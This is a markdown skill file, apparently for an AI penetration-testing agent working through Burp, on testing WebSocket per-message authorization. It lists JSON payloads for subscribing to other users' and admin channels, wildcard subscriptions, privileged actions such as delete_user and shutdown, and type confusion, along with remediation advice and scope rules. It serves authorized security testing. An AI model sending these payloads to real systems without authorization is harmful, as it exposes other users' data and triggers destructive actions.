---
skill: websocket-authorization-issues
name: WebSocket Authorization Issues Testing
version: 1.0.0
category: api
severity: high
owasp: [API1:2023, API5:2023, A01:2021]
cwe: [CWE-285, CWE-862, CWE-639]
tags: [vapt, websocket, authz, per-message]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap]
inputs: [target, ws_urls, test_user_a, test_user_b]
outputs: [findings.json, poc/, evidence/]
---
# WebSocket Authorization Issues

## Purpose
Detect authorization gaps in WebSocket connections — after the
handshake, WS messages are not authz-checked per message. A user
authenticated to WS can subscribe to / act on resources belonging to
other users or privileged scopes.

> **Novel over `46`.** 46 covers CSWSH (handshake authz via Origin).
> This skill covers **per-message authz** after handshake — channel
> subscription, message targeting, cross-user broadcast, admin ops.

## Cross-refs
- **`46-cross-site-websocket-hijacking`** — handshake authz
- **`52-horizontal-privilege-escalation`** — cross-user access
- **`53-vertical-privilege-escalation`** — role escalation
- **`57-parameter-based-authorization-bypass`** — parameter authz
- **`98-race-conditions`** — WS message race

## When to Use
Any WebSocket endpoint after handshake:
- Chat (`type: message`, `channel: X`)
- Notifications (`subscribe channel: user:123`)
- Live updates (`order: 123`)
- Collaboration (document + edits)
- Admin notifications (`admin: *`)
- Any `channel`, `room`, `topic`, `user_id`, `order_id` in WS messages

## Preconditions & Signals
- WS handshake succeeds (authN).
- Messages contain identifiers: `channel`, `room`, `user_id`,
  `order_id`, `doc_id`, `tenant_id`.
- Subscribe messages: `{"type": "subscribe", "channel": "..."}`.
- Server broadcasts messages to subscribers.
- No per-message authz check.

## Workflow

### Phase 0 — Capture WS session
1. **Enumerate WS endpoints** via `get_proxy_history` (WS tab) +
   `get_sitemap`: `/ws`, `/socket`, `/socket.io/`, `/graphql` (WS),
   `/notifications`, `/chat`, `/realtime`.
2. **Capture handshake** — cookies, `Sec-WebSocket-Protocol`, origin.
3. **Capture messages** — subscribe channels, action messages.
4. **Note message types**:
   - `subscribe`, `unsubscribe`
   - `send_message`
   - `action`
   - `ping`
   - Any `type` field

### Phase 1 — Channel subscription abuse
5. **Subscribe to own channel** (baseline) — succeeds.
6. **Subscribe to other user's channel**:
   - `{"type":"subscribe","channel":"user:2"}` (victim)
   - `{"type":"subscribe","channel":"private:123"}`
   - `{"type":"subscribe","channel":"order:2"}`
   - Observe: do you receive victim's messages?
7. **Subscribe to admin / privileged channel**:
   - `{"type":"subscribe","channel":"admin:notifications"}`
   - `{"type":"subscribe","channel":"tenant:1:admin"}`
   - `{"type":"subscribe","channel":"*"}` (wildcard!)
8. **Subscribe to all**:
   - `{"type":"subscribe","channel":"*"}`
   - `{"type":"subscribe","channel":"#"}`
   - `{"type":"subscribe","channel":">"}`
9. **Subscribe to system channel**:
   - `{"type":"subscribe","channel":"system"}`
   - `{"type":"subscribe","channel":"internal"}`

### Phase 2 — Message targeting
10. **Send message to other user**:
    ```json
    {"type":"send_message","to":"2","body":"hi"}
    ```
    (Victim receives your message — expected? Should be authz-checked.)
11. **Broadcast to channel you don't own**:
    ```json
    {"type":"broadcast","channel":"user:2","body":"spam"}
    ```
12. **Subscribe to tenant B's channel** (multi-tenant):
    ```json
    {"type":"subscribe","channel":"tenant:2:notifications"}
    ```
13. **IDOR on `channel` param**:
    ```json
    {"type":"subscribe","channel":"order:100"}    (your order is 50)
    ```

### Phase 3 — Privileged message types
14. **Admin message**:
    ```json
    {"type":"admin","action":"list_users"}
    {"type":"admin","action":"send_notification","to":"all"}
    ```
15. **Internal message**:
    ```json
    {"type":"internal","action":"config_get"}
    {"type":"internal","action":"user_export"}
    ```
16. **System message**:
    ```json
    {"type":"system","action":"shutdown"}
    ```
17. **Custom type confusion** — type confusion in message:
    ```json
    {"type":["admin","message"]}
    {"type":{"$ne":"message"}}
    ```

### Phase 4 — State / action authorization
18. **Perform actions without privilege**:
    ```json
    {"type":"delete_message","id":1}         (delete other user's message)
    {"type":"update_order","id":2,"status":"cancelled"}
    {"type":"approve_refund","id":1}
    ```
19. **Action with wrong user**:
    ```json
    {"type":"create_order","user_id":2}      (create for victim)
    ```
20. **Action on admin resource**:
    ```json
    {"type":"update_config","key":"debug","value":true}
    ```

### Phase 5 — Race conditions
21. **Subscribe + race** (cross-ref `98`):
    - Subscribe to `channel:user:2`
    - While subscribing, victim receives message
    - If message arrives before authz check completes → race
22. **Message broadcast race**:
    - 20× send_message to user 2 in parallel
    - Multiple deliveries → duplicate/spam

### Phase 6 — Message-level authz bypass
23. **JWT in message** (if WS uses per-message JWT):
    ```json
    {"type":"auth","token":"<jwt>"}
    ```
    - `alg:none` (cross-ref 72)
    - Tampered claims (cross-ref 72)
24. **Token refresh**:
    ```json
    {"type":"refresh","token":"<new-jwt>"}
    ```
    - Old token still valid after refresh?
25. **Message encryption**:
    - Is message content authenticated?
    - Can you replay messages from another session? (cross-ref 151)

### Phase 7 — Confirm + impact
26. **Confirm** — you receive data you shouldn't see (channel),
    or perform action you shouldn't (admin / cross-user).
27. **Impact**:
    - **Cross-user data leak** — subscribe to victim's channel →
      read their notifications.
    - **Admin action** — as user, send admin message.
    - **Multi-tenant leak** — cross-tenant channel.
    - **Broadcast spam** — send to all.

## Payload Library

**Subscribe to victim's channel**
```json
{"type": "subscribe", "channel": "user:2"}
{"type": "subscribe", "channel": "user:admin"}
{"type": "subscribe", "channel": "private:2"}
{"type": "subscribe", "channel": "tenant:2:notifications"}
{"type": "subscribe", "channel": "order:2"}
{"type": "subscribe", "channel": "doc:2"}
{"type": "subscribe", "channel": "room:private"}
```

**Wildcard subscribe**
```json
{"type": "subscribe", "channel": "*"}
{"type": "subscribe", "channel": "#"}
{"type": "subscribe", "channel": ">"}
{"type": "subscribe", "channel": "all"}
{"type": "subscribe", "channel": "all_messages"}
{"type": "subscribe", "channel": ""}
{"type": "subscribe", "channel": null}
```

**Admin channel**
```json
{"type": "subscribe", "channel": "admin"}
{"type": "subscribe", "channel": "admin:notifications"}
{"type": "subscribe", "channel": "admin:all"}
{"type": "subscribe", "channel": "internal"}
{"type": "subscribe", "channel": "system"}
```

**Message targeting**
```json
{"type": "send_message", "to": "2", "body": "test"}
{"type": "send_message", "to": "*", "body": "broadcast"}
{"type": "send_message", "to": "admin", "body": "test"}
{"type": "send_message", "to": "all", "body": "test"}
{"type": "broadcast", "channel": "user:2", "body": "test"}
```

**Privileged message**
```json
{"type": "admin", "action": "list_users"}
{"type": "admin", "action": "delete_user", "id": 2}
{"type": "admin", "action": "broadcast", "message": "spam"}
{"type": "admin", "action": "shutdown"}
{"type": "internal", "action": "config"}
{"type": "system", "action": "reload"}
```

**State actions**
```json
{"type": "delete_message", "id": 1}
{"type": "update_message", "id": 1, "body": "edited"}
{"type": "delete_order", "id": 2}
{"type": "update_order", "id": 2, "status": "shipped"}
{"type": "cancel_order", "id": 2}
{"type": "approve_refund", "id": 1, "amount": 1000}
```

**Type confusion**
```json
{"type": ["admin", "message"]}
{"type": {"$ne": "message"}}
{"type": "admin "}         (trailing space)
{"type": "ADMIN"}         (uppercase)
{"type": null}
{"type": true}
```

**Parameter pollution**
```json
{"type": "message", "channel": "user:1", "channel": "user:2"}
{"type": "message", "channel": ["user:1", "user:2"]}
```

**Message field injection**
```json
{"type": "message", "body": "hi", "channel": "user:2", "from": "admin"}
{"type": "message", "body": "hi", "user_id": 1}
{"type": "message", "body": "hi", "role": "admin"}
```

**WebSocket Upgrade with protocol**
```http
GET /ws HTTP/1.1
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: <key>
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: graphql-ws
Origin: https://target.example
Cookie: session=<low-priv>
```

**Per-message JWT auth**
```json
{"type": "auth", "token": "eyJ..."}
```
- Test `alg:none` (cross-ref 72)
- Test tampered claims (`role: admin`)
- Test old token after refresh

**Replay message**
```
Capture a message from session A.
Replay in session B.
If accepted → replayable.
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Subscribe to victim channel → messages received | Authz confirmed |
| Subscribe to admin channel → messages | Privileged authz |
| Wildcard subscribe | Broadcast leak |
| Send to victim → victim receives | Targeting authz |
| Admin action succeeds | Privileged action |
| State action on other user's object | Authz gap |
| Type confusion accepted | Validation gap |
| Replay accepted | Replayable |

## False Positives
- Channel is public (e.g., `public:general`).
- Server rejects unauthorized channel.
- Server filters messages before delivery.
- Victim's channel requires authz (defense).
- WAF blocks unusual message types (rare — WS is not HTTP).

## Burp MCP Hooks
- `get_proxy_history` for WS handshake + messages.
- `send_http1_request` for WS upgrade (may not support WS directly —
  check MCP server; else use Repeater WS tab).
- `set_active_editor_contents` for WS message body.
- `get_sitemap` for WS endpoints.
- **Note:** Burp MCP may not directly support WS messages — use
  Repeater WS tab or a Python WebSocket client.

## Reporting
WS endpoint, message type, payload, evidence (message received /
action succeeded), impact (cross-user data leak, admin action, tenant
leak), CVSS. Cross-ref 46 for handshake.

## Remediation
- **Per-message authz** — every message checks user / role / object
  ownership.
- **Channel allowlist** — only subscribe to channels user is a member
  of.
- **No wildcards** — reject `*`, `#`, `>`.
- **Channel authz** — `subscribe` checks membership.
- **Message authz** — `send_message` checks recipient access.
- **Action authz** — every action checks role + object ownership.
- **Type validation** — strict `type` field.
- **Message schema** — validate structure.
- **Rate limit** — per message type / per session.
- **Replay protection** — nonce / sequence number.
- **Session-bound WS** — user session determines permissions.
- **Rebind on privilege change**.
- **Log & monitor** — alert on suspicious patterns.
- **Test in CI** — authz tests for WS.

## Safety & Rules
- Authorized scope only.
- Use test accounts (A + B) — attacker subscribes to victim's channel.
- **Do not** send real spam / broadcast to real users.
- **Do not** trigger admin actions on production.
- **Do not** execute destructive actions (shutdown, delete).
- Stop at proof of authz gap.
- Clean up (unsubscribe, close WS).
- Log every message.

## References
- OWASP API Security Top 10 2023: API1, API5
- CWE-285 / CWE-862 / CWE-639
- OWASP: "WebSocket Security"
- "WebSocket authorization" research

## Card

```markdown
---
skill: websocket-authorization-issues
card: true
full: full/174-websocket-authorization-issues.md
severity: high
---
# WebSocket Authorization Issues — Card

## Purpose
Per-message authz gap — subscribe / send / action on others' channels.

## Load when
- WS handshake succeeds
- Messages have `channel`, `room`, `user_id`, `order_id`
- Subscribe / send actions
- Multi-tenant WS

## Signals
- `{"type":"subscribe","channel":"user:2"}` accepted
- `{"type":"subscribe","channel":"*"}` accepted
- `{"type":"send_message","to":"2"}` delivered
- `{"type":"admin","action":"..."}` accepted as low-priv
- `{"type":"message","channel":["user:1","user:2"]}` accepted

## Top payloads
| Attack | Payload |
|---|---|
| Subscribe victim | `{"type":"subscribe","channel":"user:2"}` |
| Wildcard | `{"type":"subscribe","channel":"*"}` |
| Admin channel | `{"type":"subscribe","channel":"admin"}` |
| Send to victim | `{"type":"send_message","to":"2"}` |
| Admin action | `{"type":"admin","action":"list_users"}` |
| Tenant leak | `{"type":"subscribe","channel":"tenant:2:notifications"}` |
| Type confusion | `{"type":["admin","message"]}` |
| Replay | replay captured message |

## MCP tools
`get_proxy_history` (WS capture), `set_active_editor_contents` for
message body. **Note:** Burp MCP may not support WS — use Repeater
WS tab or Python WS client.

## Confirmed when
- Victim's channel messages received
- Admin action succeeded as low-priv
- Cross-tenant channel data received

## Cross-refs
- **46 CSWSH** (handshake authz)
- **52 IDOR** · **53 vertical** · **57 param**
- **98 race**
```